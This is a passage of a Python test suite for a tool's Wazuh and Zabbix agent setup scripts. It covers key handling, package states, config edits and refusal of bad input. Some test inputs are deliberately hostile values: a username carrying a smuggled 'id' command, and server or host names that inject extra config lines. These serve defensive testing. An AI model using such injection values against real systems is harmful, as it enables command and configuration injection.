        (state / "wazuh-by-kiz").write_text(hashlib.sha256(conf.encode()).hexdigest() + "\n")
        r = self.ok(conf=conf)
        self.assertEqual(r.returncode, 0, r.stderr)
        # the note of an install kiz began, and an ossec.conf someone wrote since (a Wazuh a person installed)
        r = self.ok(conf=conf.replace("<client/>", "<client><server/></client>"))
        self.assertEqual(r.returncode, 1)
        self.assertIn("was not set up by kiz", r.stderr)
        # a note others could have written is no note of kiz's
        state.chmod(0o775)
        self.addCleanup(state.chmod, 0o700)
        r = self.ok(conf="<ossec_config>\n  <client/>\n</ossec_config>\n")
        self.assertEqual(r.returncode, 1)
        self.assertIn("was not set up by kiz", r.stderr)

    def test_an_agent_kiz_did_not_set_up_is_left_as_it_is(self):
        # agent.remote_conf=0 alone is a setting of Wazuh's anyone may choose: no mark of kiz's
        for opts in (None, "agent.remote_conf=0\n"):
            with self.subTest(opts=opts):
                r = self.ok(conf="<ossec_config>\n  <client/>\n</ossec_config>\n", opts=opts)
                self.assertEqual(r.returncode, 1)
                self.assertIn("The Wazuh agent on app01 was not set up by kiz", r.stderr)
                self.assertIn("sudo apt-get purge wazuh-agent", r.stderr)

    def test_sudo_that_records_what_commands_read_or_cannot_be_read_stops_it(self):
        for says in ("    env_reset, log_input\n", "    log_stdin, env_reset\n", "    (ALL) NOPASSWD: LOG_INPUT: ALL\n",
                     "    log_input,use_pty\n"):
            with self.subTest(says=says):
                r = self.ok(says=says)
                self.assertEqual(r.returncode, 1)
                self.assertIn("sudo here records what the commands it runs read", r.stderr)
        for says in ("    (ALL) NOPASSWD: NOLOG_INPUT: ALL\n", "    !log_input, !log_stdin\n", "    log_output\n"):
            with self.subTest(says=says):
                self.assertEqual(self.ok(says=says).returncode, 0)
        # sudo said nothing kiz can read as its settings (sudo-rs and sudo both start with these lines)
        for env in ({"SUDO_FAIL": "1"}, {"KIZ_SUDO_USER": ""}, {"KIZ_SUDO_USER": "a;id"}, {"SUDO_SAYS": ""},
                    {"SUDO_SAYS": "something else\n"}):
            with self.subTest(env=env):
                r = self.ok(**env)
                self.assertEqual(r.returncode, 1)
                self.assertIn("kiz could not read sudo's settings", r.stderr)

    def test_the_key_is_the_line_with_this_runs_word_and_nothing_else(self):
        key = base64.b64encode(b"007 app01 any 0").decode()   # a sample: not a key of any agent
        nonce = "0123456789abcdef" * 2
        for sent, rc, out in ((f"kiz-key {nonce} {key}\n", 0, key),
                              # sudo did not take the password it was given: it comes first, and is no key
                              (f"the-password\nkiz-key {nonce} {key}\n", 1, ""),
                              (f"kiz-key {'f' * 32} {key}\n", 1, ""), ("", 1, "")):
            with self.subTest(sent=sent[:20]):
                r = subprocess.run(["bash", "-c", 'source "$1"; kiz_wazuh_read_key app01', "-",
                                    str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True,
                                   env={"PATH": os.environ["PATH"], "KIZ_FROM_PC": "1", "KIZ_NONCE": nonce},
                                   input=sent, timeout=30)
                self.assertEqual((r.returncode, r.stdout), (rc, out), r.stderr)
                if rc:
                    self.assertIn("nothing was changed here", r.stderr)
                    self.assertNotIn("the-password", r.stderr)

class WazuhInstalledTest(unittest.TestCase):
    """kiz_wazuh_installed (scripts/wazuh-agent-setup.sh): whether the Wazuh agent's package is installed and at which
    version, as both the PC's check (scripts/scan-install.sh) and the root process take it."""

    def said(self, tool, out, rc=0):
        with tempfile.TemporaryDirectory() as tmp:
            b = Path(tmp)
            bash = shutil.which("bash")
            (b / tool).write_text(f'#!{bash}\nprintf "%s" {shlex.quote(out)}\nexit {rc}\n')
            (b / tool).chmod(0o755)
            # only the stand-in on PATH: this machine's own dpkg-query must not answer for an rpm server
            r = subprocess.run([bash, "-c", 'source "$1"; kiz_wazuh_installed', "-",
                                str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True,
                               env={"PATH": str(b)}, timeout=30)
            self.assertEqual(r.returncode, 0, r.stderr)
            return r.stdout

    def test_each_package_state_reads_alike(self):
        for out, rc, want in (("install ok installed 4.14.10-1", 0, "4.14.10-1\n"),
                              ("hold ok installed 4.14.10-1", 0, "4.14.10-1\n"),
                              ("deinstall ok config-files 4.14.10-1", 0, ""),
                              ("unknown ok not-installed ", 0, ""),
                              ("", 1, ""),
                              ("install ok half-configured 4.14.10-1", 0, "broken\n"),
                              ("install reinstreq half-installed 4.14.10-1", 0, "broken\n"),
                              ("", 2, "unknown\n")):
            with self.subTest(out=out):
                self.assertEqual(self.said("dpkg-query", out, rc), want)
        for out, rc, want in (("(none):4.14.10-1", 0, "4.14.10-1\n"), ("1:4.14.10-1", 0, "1:4.14.10-1\n"),
                              ("package wazuh-agent is not installed", 1, ""),
                              ("error: rpmdb open failed", 1, "unknown\n")):
            with self.subTest(rpm=out):
                self.assertEqual(self.said("rpm", out, rc), want)


class WazuhAgentSetupRunTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh run on an agent that is installed already (an older version), in a folder that
    stands for /, with the package tools recorded. The package's upgrade restarts the agent: by then it must have its
    new key and enrollment off, or a rejected old key would enroll again through 1515 under its name."""

    OLD = "001 app01 any " + "ff" * 32
    NEW = "003 app01 any " + "0123456789abcdef" * 4

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        t = Path(self.tmp.name)
        self.root, self.bin, self.log = t / "root", t / "bin", t / "calls.log"
        self.etc = self.root / "var/ossec/etc"
        self.etc.mkdir(parents=True)
        for d in ("usr/share/keyrings", "etc/apt/sources.list.d"):
            (self.root / d).mkdir(parents=True)
        (self.etc / "client.keys").write_text(self.OLD + "\n")
        (self.etc / "local_internal_options.conf").write_text("")
        self.bin.mkdir()
        keys, conf = self.etc / "client.keys", self.etc / "ossec.conf"
        # what the agent would restart with when the package's scripts restart it
        self.stub("apt-get", f'if [[ "$1" == install ]]; then echo "  keys=$(cat {keys}) enrollment-off=$(grep -c "<enabled>no</enabled>" {conf})" >> {self.log}; fi')
        self.stub("dpkg-query", 'echo "install ok installed 4.14.8-1"')
        # Wazuh's site serves its signing key (the tests' own, pinned below); github.com serves nothing
        from tests.test_agent_repositories import Keys
        self.key = Keys.get().vendor
        (t / "wazuh.key").write_bytes(self.key[1])
        (t / "gnupg").mkdir(mode=0o700)
        self.stub("curl", 'out=""; url=""; while [[ $# -gt 0 ]]; do case "$1" in -o) out="$2"; shift 2 ;; -*) shift ;; *) url="$1"; shift ;; esac; done\n'
                  f'[[ "$url" == https://packages.wazuh.com/key/GPG-KEY-WAZUH ]] || exit 22; cp {t}/wazuh.key "$out"')
        for tool in ("apt-mark", "getent", "systemctl"):
            self.stub(tool)

    def stub(self, name, body=""):
        f = self.bin / name
        f.write_text(f'#!{shutil.which("bash")}\necho "{name} $*" >> {self.log}\n{body}\n')
        f.chmod(0o755)

    def run_it(self, conf, **env):
        (self.etc / "ossec.conf").write_text(conf)
        # the line's values; curl here downloads nothing (as on a server that cannot reach github.com)
        import base64, gzip
        gz = lambda f: base64.b64encode(gzip.compress((REPO / f).read_bytes())).decode()
        line = {"BETTERLEAKS_VERSION": "1.9.0", "BETTERLEAKS_SHA256_LINUX_X64": "a" * 64,
                "BETTERLEAKS_SHA256_LINUX_ARM64": "b" * 64, "KIZ_AGENT_GZ": gz("scripts/kiz-agent"),
                "KIZ_BL_CONFIG_GZ": gz("config/betterleaks.toml")}
        return subprocess.run(["bash", "-c", 'source "$1"; kiz_wazuh_setup "$2" "$3"', "-",
                               str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root), self.NEW],
                              capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=60,
                              env={"PATH": f"{self.bin}:{os.environ['PATH']}", "WAZUH_VERSION": "4.14.9",
                                   "WAZUH_MANAGER": "10.0.0.5", "WAZUH_AGENT_NAME": "app01",
                                   "WAZUH_REPO_KEY_FPR": self.key[0], "GNUPGHOME": str(Path(self.tmp.name) / "gnupg"),
                                   "KIZ_OWNER_UID": str(os.getuid()), **line, **env})

    def test_without_betterleaks_wazuh_and_the_kiz_agent_are_set_up_and_restarted_once(self):
        for env in ({}, {"BETTERLEAKS_SHA256_LINUX_X64": "c" * 64}):   # curl gives no file / another hash
            with self.subTest(env=env):
                r = self.run_it(WazuhAgentKeyTest.PACKAGE, **env)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("kiz could not install Betterleaks", r.stderr)
                self.assertEqual(self.calls().count("systemctl restart wazuh-agent"), 1)
                [agent] = (self.root / "opt/kiz-agent/sets").glob("*/kiz-agent")
                self.assertFalse((agent.parent / "betterleaks").exists())
                self.assertIn("<tag>kiz-agent</tag>", (self.etc / "ossec.conf").read_text())
                self.log.unlink()

    def calls(self):
        return self.log.read_text().splitlines() if self.log.exists() else []

    def test_the_new_key_and_enrollment_off_are_in_place_before_the_package_and_the_one_restart(self):
        r = self.run_it(WazuhAgentKeyTest.PACKAGE)
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = self.calls()
        install = next(i for i, c in enumerate(calls) if c.startswith("apt-get install "))
        self.assertEqual(calls[install + 1], f"  keys={self.NEW} enrollment-off=1")
        restarts = [i for i, c in enumerate(calls) if c == "systemctl restart wazuh-agent"]
        self.assertEqual(len(restarts), 1)
        self.assertGreater(restarts[0], install)
        self.assertEqual((self.etc / "client.keys").read_text(), self.NEW + "\n")
        # the kiz agent too, run by the one restart
        self.assertEqual(len(list((self.root / "opt/kiz-agent/sets").glob("*/kiz-agent"))), 1)
        self.assertIn("<tag>kiz-agent</tag>", (self.etc / "ossec.conf").read_text())

    def test_a_package_removed_with_its_settings_left_is_installed_again(self):
        # dpkg's config-files: the version is still on record, the programs are gone (PR #115's review, M4)
        self.stub("dpkg-query", 'if [[ "$*" == *Status* ]]; then echo "deinstall ok config-files 4.14.9-1"; '
                                'else echo 4.14.9-1; fi')
        r = self.run_it(WazuhAgentKeyTest.PACKAGE)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(any(c.startswith("apt-get install ") for c in self.calls()), self.calls())

    def test_a_run_that_stops_before_the_switch_keeps_the_kiz_agent_wazuh_runs(self):
        # the same inputs again: the new set is the one there, which must not go with the stopped run
        self.assertEqual(self.run_it(WazuhAgentKeyTest.PACKAGE).returncode, 0)
        [agent] = (self.root / "opt/kiz-agent/sets").glob("*/kiz-agent")
        conf = (self.etc / "ossec.conf").read_text()
        self.stub("apt-mark", "exit 1")                       # a step after the set is made, before the switch
        self.assertNotEqual(self.run_it(conf).returncode, 0)
        self.assertEqual(list((self.root / "opt/kiz-agent/sets").glob("*/kiz-agent")), [agent])
        self.assertIn(str(agent.relative_to(self.root)), (self.etc / "ossec.conf").read_text())

    def test_a_half_installed_package_changes_nothing(self):
        self.stub("dpkg-query", 'if [[ "$*" == *Status* ]]; then echo "install ok half-configured 4.14.9-1"; '
                                'else echo 4.14.9-1; fi')
        r = self.run_it(WazuhAgentKeyTest.PACKAGE)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("half installed or half removed", r.stderr)
        self.assertFalse(any(c.startswith("apt-get") for c in self.calls()))

    def test_a_run_that_installed_the_package_and_stopped_notes_the_settings_it_left(self):
        # taken up again as kiz's (PR #115's review, H1), and only that ossec.conf (the review's round 1)
        import hashlib
        note = self.root / "var/lib/kiz-agent/wazuh-by-kiz"
        installed = self.root / "installed"
        self.stub("dpkg-query", f'[[ -f {installed} ]] && echo "install ok installed 4.14.9-1" || exit 1')
        self.stub("apt-get", f'[[ "$1" == install ]] && touch {installed}; true')
        self.stub("apt-mark", "exit 1")                        # the step after the package
        self.stub("getent", "exit 2")                          # a new server: no wazuh group before the package
        r = self.run_it(WazuhAgentKeyTest.PACKAGE)
        self.stub("getent")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual((note.parent.stat().st_mode & 0o777, note.read_text()),
                         (0o700, hashlib.sha256((self.etc / "ossec.conf").read_bytes()).hexdigest() + "\n"))
        # a next run that stops too notes the ossec.conf it leaves (the review's round 2)
        self.assertNotEqual(self.run_it((self.etc / "ossec.conf").read_text()).returncode, 0)
        self.assertEqual(note.read_text(), hashlib.sha256((self.etc / "ossec.conf").read_bytes()).hexdigest() + "\n")
        # the next run finishes it: kiz's settings in ossec.conf say it from then on
        self.stub("apt-mark")
        self.assertEqual(self.run_it((self.etc / "ossec.conf").read_text()).returncode, 0)
        self.assertFalse(note.exists())

    def test_a_run_that_stopped_before_the_package_came_notes_nothing(self):
        note = self.root / "var/lib/kiz-agent/wazuh-by-kiz"
        self.stub("dpkg-query", "exit 1")
        self.stub("apt-get", '[[ "$1" == install ]] && exit 100; true')   # the package did not come
        self.assertNotEqual(self.run_it(WazuhAgentKeyTest.PACKAGE).returncode, 0)
        self.assertFalse(note.exists())
        # nor on a server whose agent was there before kiz
        self.stub("dpkg-query", 'echo "install ok installed 4.14.8-1"')
        self.stub("apt-mark", "exit 1")
        self.assertNotEqual(self.run_it(WazuhAgentKeyTest.PACKAGE).returncode, 0)
        self.assertFalse(note.exists())

    def test_a_note_folder_that_is_a_link_is_not_followed(self):
        # the old note goes only once the folders are checked (the review's round 2)
        other = Path(self.tmp.name) / "elsewhere"
        other.mkdir()
        (other / "wazuh-by-kiz").write_text("x\n")
        (self.root / "var/lib").mkdir(parents=True, exist_ok=True)
        (self.root / "var/lib/kiz-agent").symlink_to(other)
        self.stub("dpkg-query", "exit 1")
        r = self.run_it(WazuhAgentKeyTest.PACKAGE)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("is a link", r.stderr)
        self.assertTrue((other / "wazuh-by-kiz").exists())

    def test_a_switch_whose_last_step_fails_keeps_the_set_it_names(self):
        # ossec.conf named the new set, then a step after it failed: that set must stay (the review's round 2)
        self.assertEqual(self.run_it(WazuhAgentKeyTest.PACKAGE).returncode, 0)
        conf = (self.etc / "ossec.conf").read_text()
        (self.root / "var/lib/kiz-agent/last").mkdir()          # rm -f cannot remove it
        self.assertNotEqual(self.run_it(conf, KIZ_SECRETS_SKIP="master.key").returncode, 0)
        named = re.search(r"<command>/(opt/kiz-agent/sets/[A-Za-z0-9]+/kiz-agent)</command>",
                          (self.etc / "ossec.conf").read_text())[1]
        self.assertTrue((self.root / named).exists(), named)

    def test_a_package_that_cannot_be_read_changes_nothing(self):
        # dpkg-query's 2: an error, not "no such package" (the review's round 1)
        self.stub("dpkg-query", "exit 2")
        r = self.run_it(WazuhAgentKeyTest.PACKAGE)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not read whether the Wazuh agent's package is installed", r.stderr)
        self.assertFalse(any(c.startswith("apt-get") for c in self.calls()))

    def test_a_restart_that_fails_keeps_the_kiz_agent_before_it(self):
        # the old set goes once the agent runs the new one (the review's round 1)
        self.assertEqual(self.run_it(WazuhAgentKeyTest.PACKAGE).returncode, 0)
        [old] = (self.root / "opt/kiz-agent/sets").glob("*/kiz-agent")
        conf = (self.etc / "ossec.conf").read_text()
        self.stub("systemctl", '[[ "$1" == restart ]] && exit 1; true')
        self.assertNotEqual(self.run_it(conf, KIZ_SECRETS_SKIP="master.key").returncode, 0)
        sets = sorted((self.root / "opt/kiz-agent/sets").glob("*/kiz-agent"))
        self.assertEqual(len(sets), 2)
        self.assertIn(old, sets)

    def test_settings_kiz_cannot_read_stop_it_before_the_key_or_the_package_changes(self):
        # one-line <enrollment>: enrollment cannot be turned off, so the old key stays as it was
        conf = WazuhAgentKeyTest.PACKAGE.replace("    <enrollment>\n      <enabled>yes</enabled>",
                                                  "    <enrollment><enabled>yes</enabled>")
        r = self.run_it(conf)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("nothing was changed", r.stderr)
        self.assertEqual((self.etc / "client.keys").read_text(), self.OLD + "\n")
        self.assertEqual((self.etc / "ossec.conf").read_text(), conf)
        self.assertFalse(any(c.startswith("apt-get") for c in self.calls()))
        self.assertNotIn("systemctl restart wazuh-agent", self.calls())


class ZabbixAgentSetupTest(unittest.TestCase):
    """scripts/zabbix-agent-setup.sh, run as root on a target server by the line ./kiz scan <target> prints.

    The agent sends to kiz server only (no port of its own), with kiz's key (PSK): Zabbix takes no other
    registration (bootstrap.py). The key is pasted on the target where the line asks for it (hidden; the PC's
    ./kiz agent-key --copy puts it on the clipboard) and goes to a file only root and the agent read; it is never
    on a command line or a screen.
    """

    # the package's own file (its folder here is the test's): kiz.conf is read through its first Include
    MAIN = "LogFile=/var/log/zabbix/zabbix_agent2.log\nServer=127.0.0.1\nServerActive=127.0.0.1\nHostname=Zabbix server\n" \
           "Include={dir}/*.conf\nInclude=./zabbix_agent2.d/plugins.d/*.conf\n"
    KEY = "0123456789abcdef" * 4

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.d = Path(self.tmp.name)
        (self.d / "zabbix_agent2.d").mkdir()
        self.main = self.d / "zabbix_agent2.conf"
        self.MAIN = self.MAIN.format(dir=self.d / "zabbix_agent2.d")
        self.main.write_text(self.MAIN)

    def fn(self, call):
        return subprocess.run(["bash", "-c", f'source "$1"; {call}', "-", str(REPO / "scripts" / "zabbix-agent-setup.sh")],
                              capture_output=True, text=True, env={"PATH": os.environ["PATH"]},
                              stdin=subprocess.DEVNULL, timeout=30)

    def conf(self, server="10.0.0.5", name="app01"):
        (self.d / "kiz.psk").write_text(self.KEY + "\n")
        return self.fn(f'kiz_zabbix_conf "{self.main}" "{self.d}/zabbix_agent2.d" "{server}" "{name}" "{self.d}/kiz.psk"')

    def settings(self):
        out = {}
        for f in (self.main, self.d / "zabbix_agent2.d" / "kiz.conf"):
            for line in f.read_text().splitlines():
                if line and not line.startswith("#") and "=" in line:
                    k, v = line.split("=", 1)
                    if k == "Include":                                      # one per folder: many are fine
                        continue
                    self.assertNotIn(k, out, f"{k} is set twice (the agent stops on that)")
                    out[k] = v
        return out

    def test_the_agent_sends_to_kiz_server_with_the_key_and_listens_nowhere(self):
        r = self.conf()
        self.assertEqual(r.returncode, 0, r.stderr)
        s = self.settings()
        self.assertEqual(s["Server"], "")                              # no passive checks: no port opened
        self.assertEqual((s["ServerActive"], s["Hostname"], s["HostMetadata"]), ("10.0.0.5", "app01", "kiz"))
        # the key's name follows the key, as kiz server names it (bootstrap.agent_psk_identity)
        from kiz_core.zabbix.bootstrap import agent_psk_identity
        self.assertEqual((s["TLSConnect"], s["TLSAccept"], s["TLSPSKIdentity"]), ("psk", "psk", agent_psk_identity(self.KEY)))
        self.assertEqual(s["TLSPSKFile"], f"{self.d}/kiz.psk")
        self.assertEqual(s["LogFile"], "/var/log/zabbix/zabbix_agent2.log")   # the rest is kept

    def test_running_it_again_or_for_a_new_address_changes_only_kiz_s_lines(self):
        for server in ("10.0.0.5", "10.0.0.5", "127.0.0.1"):
            self.assertEqual(self.conf(server=server).returncode, 0)
        self.assertEqual(self.settings()["ServerActive"], "127.0.0.1")

    def test_a_value_that_would_break_the_settings_is_refused(self):
        for server, name in (("10.0.0.5\nServer=0.0.0.0/0", "app01"), ("10.0.0.5", "app01\nServer=x"), ("", "app01")):
            with self.subTest(server=server, name=name):
                self.assertNotEqual(self.conf(server=server, name=name).returncode, 0)
                self.assertEqual(self.main.read_text(), self.MAIN)

    def ask(self, typed, have=False):
        """kiz_zabbix_ask_key: the key is pasted on the target (hidden), never sent to it from the PC."""
        tty = self.d / "tty"
        tty.write_text(typed)
        if have:
            (self.d / "kiz.psk").write_text(self.KEY + "\n")
        return subprocess.run(["bash", "-c", f'source "$1"; kiz_zabbix_ask_key "{self.d}/kiz.psk" app01', "-",
                               str(REPO / "scripts" / "zabbix-agent-setup.sh")], capture_output=True, text=True,
                              env={"PATH": os.environ["PATH"], "KIZ_TTY": str(tty)}, stdin=subprocess.DEVNULL, timeout=30)

    def test_the_key_is_pasted_hidden_and_said_where_it_comes_from(self):
        r = self.ask(self.KEY + "\n")
        self.assertEqual((r.returncode, r.stdout), (0, self.KEY))
        self.assertNotIn(self.KEY, r.stderr)                               # the prompt shows no key
        self.assertIn("./kiz agent-key --copy zabbix app01", r.stderr)                  # where to get it
        # the place to paste is the last thing on the screen, after how to get the key (2026-11-15, the user)
        self.assertTrue(r.stderr.endswith("Agent key: received. Working on it: this can take a minute or two\n"), r.stderr)
        # shown on the target: "your PC" alone read as "run it here" (2026-11-15, the user)
        here = subprocess.run(["hostname"], capture_output=True, text=True).stdout.strip()
        self.assertIn(f"On your PC (not here on {here}), in the kiz folder", r.stderr)

    def test_the_key_typed_on_a_terminal_is_not_echoed(self):
        # a real terminal: with echo on, the pasted key would stay on the screen (and in the scrollback)
        import pty
        import select
        pid, fd = pty.fork()
        if pid == 0:
            os.execvpe("bash", ["bash", "-c", f'source "$1"; kiz_zabbix_ask_key "{self.d}/kiz.psk" app01 > "{self.d}/out"',
                                "-", str(REPO / "scripts" / "zabbix-agent-setup.sh")],
                       {"PATH": os.environ["PATH"], "KIZ_TTY": "/dev/tty"})
        seen = b""
        try:
            import termios
            while b"not shown" not in seen:                     # the prompt, then the key
                if select.select([fd], [], [], 10)[0]:
                    seen += os.read(fd, 1024)
                else:
                    self.fail(f"no prompt: {seen!r}")
            # typed once read -s has turned echo off, as a person pastes after the prompt (before: no proof)
            for _ in range(100):
                if not termios.tcgetattr(fd)[3] & termios.ECHO:
                    break
                time.sleep(0.05)
            else:
                self.fail("the terminal kept echoing: the key would show")
            os.write(fd, (self.KEY + "\n").encode())
            while True:
                if not select.select([fd], [], [], 10)[0]:
                    break
                try:
                    chunk = os.read(fd, 1024)
                except OSError:
                    break
                if not chunk:
                    break
                seen += chunk
        finally:
            # a failed check above leaves the script waiting for its key: end it, or waitpid would wait for ever
            done, status = os.waitpid(pid, os.WNOHANG)
            if not done:
                time.sleep(1)
                done, status = os.waitpid(pid, os.WNOHANG)
            if not done:
                os.kill(pid, signal.SIGKILL)
                _, status = os.waitpid(pid, 0)
        self.assertEqual(os.waitstatus_to_exitcode(status), 0, seen)
        self.assertNotIn(self.KEY.encode(), seen)                     # the terminal showed no key
        self.assertEqual((self.d / "out").read_text(), self.KEY)      # yet the script got it

    def test_the_key_is_asked_again_when_one_is_there(self):
        # kiz server moved or its key changed: an old key file kept the agent unregistered for good
        new = "cd" * 32
        r = self.ask(new + "\n", have=True)
        self.assertEqual((r.returncode, r.stdout), (0, new))
        self.assertIn("./kiz agent-key --copy zabbix app01", r.stderr)

    def test_what_is_no_key_is_refused(self):
        for typed in ("\n", "not-hex\n", "abc\n", "a" * 33 + "\n"):
            with self.subTest(typed=typed):
                r = self.ask(typed)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("./kiz agent-key --copy zabbix app01", r.stderr)

    def test_the_key_file_only_root_and_the_agent_read(self):
        r = self.fn(f'kiz_zabbix_key_write {self.KEY} "{self.d}/kiz.psk"')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.d / "kiz.psk").read_text(), self.KEY + "\n")
        self.assertEqual((self.d / "kiz.psk").stat().st_mode & 0o777, 0o640)
        self.assertEqual([x.name for x in self.d.iterdir() if x.name.startswith("kiz.psk")], ["kiz.psk"])


class ZabbixAgentSetupSafetyTest(ZabbixAgentSetupTest):
    """The setup script's checks before it changes anything (review 2026-11-14)."""

    REPO = "[zabbix]\nname=Zabbix\nbaseurl=https://repo.zabbix.com/zabbix/8.0/stable/rhel/9/$basearch/\n\n" \
           "[zabbix-non-supported]\nname=Zabbix non supported\nbaseurl=https://repo.zabbix.com/non-supported/rhel/9/$basearch/"

    def test_the_agent_is_held_on_every_run_not_only_when_it_is_installed(self):
        # an agent of the right version someone unheld would follow apt upgrade past kiz server's Zabbix
        # (CodeRabbit, PR #2): the hold and the exclude are set again each run (both do nothing when set)
        script = (REPO / "scripts" / "zabbix-agent-setup.sh").read_text()
        self.assertRegex(script, r"\n  fi\n  apt-mark hold zabbix-agent2 >/dev/null")
        self.assertRegex(script, r"\n  kiz_zabbix_rpm_agent [^\n]*\n  kiz_zabbix_exclude /etc/yum.repos.d/zabbix.repo ")

    def test_without_zabbix_s_repo_file_the_exclude_says_why_and_stops_nothing(self):
        # no repo file: dnf has nowhere to take a newer agent from (a mirror's file, say); every run sets it now
        r = self.fn(f'kiz_zabbix_exclude "{self.d}/zabbix.repo"')
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(f"{self.d}/zabbix.repo", r.stderr)
        self.assertFalse((self.d / "zabbix.repo").exists())

    def test_rhel_holds_the_agent_in_zabbix_s_own_section(self):
        repo = self.d / "zabbix.repo"
        repo.write_text(self.REPO)                                          # no newline at the end
        for _ in range(2):
            self.assertEqual(self.fn(f'kiz_zabbix_exclude "{repo}"').returncode, 0)
        import configparser
        c = configparser.ConfigParser()
        c.read_string(repo.read_text())
        self.assertEqual(c["zabbix"]["exclude"], "zabbix-agent2")
        self.assertNotIn("exclude", c["zabbix-non-supported"])
        self.assertEqual(repo.read_text().count("exclude="), 1)

    def test_an_exclude_the_section_already_has_keeps_its_packages_and_gets_the_agent(self):
        # kiz adds the agent to the line there, not a second exclude= line (dnf takes the last one only)
        import configparser
        for line, key in (("exclude=zabbix-sender", "exclude"), ("exclude = zabbix-sender", "exclude"),
                          ("excludepkgs=zabbix-sender", "excludepkgs")):
            with self.subTest(line=line):
                repo = self.d / "zabbix.repo"
                repo.write_text(self.REPO.replace("[zabbix]\n", f"[zabbix]\n{line}\n"))
                for _ in range(2):
                    self.assertEqual(self.fn(f'kiz_zabbix_exclude "{repo}"').returncode, 0)
                c = configparser.ConfigParser()
                c.read_string(repo.read_text())
                self.assertEqual([k for k in c["zabbix"] if k.startswith("exclude")], [key], repo.read_text())
                self.assertEqual(c["zabbix"][key].split(), ["zabbix-sender", "zabbix-agent2"])

    def test_with_two_exclude_lines_the_one_dnf_reads_has_the_agent(self):
        # dnf keeps the last of the same key: the agent in the first one only would be no exclude at all
        repo = self.d / "zabbix.repo"
        repo.write_text(self.REPO.replace("[zabbix]\n", "[zabbix]\nexclude=foo\nexclude=bar\n"))
        for _ in range(2):
            self.assertEqual(self.fn(f'kiz_zabbix_exclude "{repo}"').returncode, 0)
        section = repo.read_text().split("[zabbix-non-supported]")[0]
        lines = [l for l in section.splitlines() if l.startswith("exclude")]
        self.assertEqual(lines, ["exclude=foo zabbix-agent2", "exclude=bar zabbix-agent2"])
        self.assertNotIn("zabbix-agent2", repo.read_text().split("[zabbix-non-supported]")[1])

    def rpm_agent(self, installed="", release="8.0", moves=True, want="8.0.1", fails=False):
        """kiz_zabbix_rpm_agent with stand-ins: rpm answers from state files, dnf logs and (moves) installs."""
        b = self.d / "bin"
        b.mkdir(exist_ok=True)
        st = self.d / "state"
        st.mkdir(exist_ok=True)
        (self.d / "calls").unlink(missing_ok=True)
        (st / "agent").write_text(installed)
        (st / "release").write_text(release)
        (self.d / "zabbix.repo.rpmnew").unlink(missing_ok=True)
        (self.d / "zabbix.repo.kiz-old").unlink(missing_ok=True)
        (b / "rpm").write_text(f"""#!/usr/bin/env bash
echo "rpm $*" >> {self.d}/calls
case "$*" in
  -Uvh*) [[ " $* " == *" --oldpackage "* ]] || [[ "$(cat {st}/release)" < 8.0 ]] || exit 1
         echo 8.0 > {st}/release; [[ ! -f {self.d}/zabbix.repo ]] || printf "[zabbix]\\nbaseurl=8.0\\n" > {self.d}/zabbix.repo.rpmnew ;;
  "-q "*zabbix-agent2) [[ -s {st}/agent ]] || {{ echo "package zabbix-agent2 is not installed"; exit 1; }}; [[ "$*" == *VERSION* ]] && cat {st}/agent; exit 0 ;;
  "-q "*zabbix-release) [[ -s {st}/release ]] || exit 1; [[ "$*" == *VERSION* ]] && cat {st}/release; exit 0 ;;
  "-qp "*) echo "zabbix-release 8.0 2.el9" ;;
esac
""")
        from tests.test_agent_repositories import Keys
        key = Keys.get().vendor
        (self.d / "zabbix.key").write_bytes(key[1])
        (self.d / "gnupg").mkdir(mode=0o700, exist_ok=True)
        (b / "curl").write_text('#!/usr/bin/env bash\nout=""; url=""; while [[ $# -gt 0 ]]; do case "$1" in -o) out="$2"; shift 2 ;; -*) shift ;; *) url="$1"; shift ;; esac; done\n'
                                f'echo "curl $url" >> {self.d}/calls\n'
                                f'case "$url" in */RPM-GPG-KEY-ZABBIX-*) cp {self.d}/zabbix.key "$out" ;; *.rpm) echo rpm > "$out" ;; *) exit 22 ;; esac\n')
        (b / "rpmkeys").write_text(f'#!/usr/bin/env bash\necho "rpmkeys $*" >> {self.d}/calls\n'
                                   '[[ "$1" == --dbpath ]] && shift 2\n[[ "$1" == -K ]] && echo "$2: digests signatures OK"\nexit 0\n')
        for f in ("curl", "rpmkeys"):
            (b / f).chmod(0o755)
        move = f'v="${{@: -1}}"; printf %s "${{v#zabbix-agent2-}}" > {st}/agent' if moves else ":"
        (b / "dnf").write_text(f'#!/usr/bin/env bash\necho "dnf $*" >> {self.d}/calls\n{move}\n'
                               + ("exit 1\n" if fails else ""))
        for f in ("rpm", "dnf"):
            (b / f).chmod(0o755)
        r = subprocess.run(["bash", "-c", f'source "$1"; kiz_zabbix_rpm_agent "$2" {want} 8.0 9 {self.d}/zabbix.repo {key[0]}', "-",
                            str(REPO / "scripts" / "zabbix-agent-setup.sh"), str(b / "dnf")],
                           capture_output=True, text=True, env={"PATH": f"{b}:{os.environ['PATH']}", "GNUPGHOME": str(self.d / "gnupg")},
                           stdin=subprocess.DEVNULL, timeout=30)
        calls = (self.d / "calls").read_text() if (self.d / "calls").exists() else ""
        return r, calls

    def test_a_newer_version_is_installed_with_kiz_s_exclude_left_in_place(self):
        # an exclude taken out and not put back (a failed install) would let dnf upgrade past kiz server's Zabbix
        r, calls = self.rpm_agent(installed="8.0.0")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("install -y -q --disableexcludes=zabbix zabbix-agent2-8.0.1", calls)
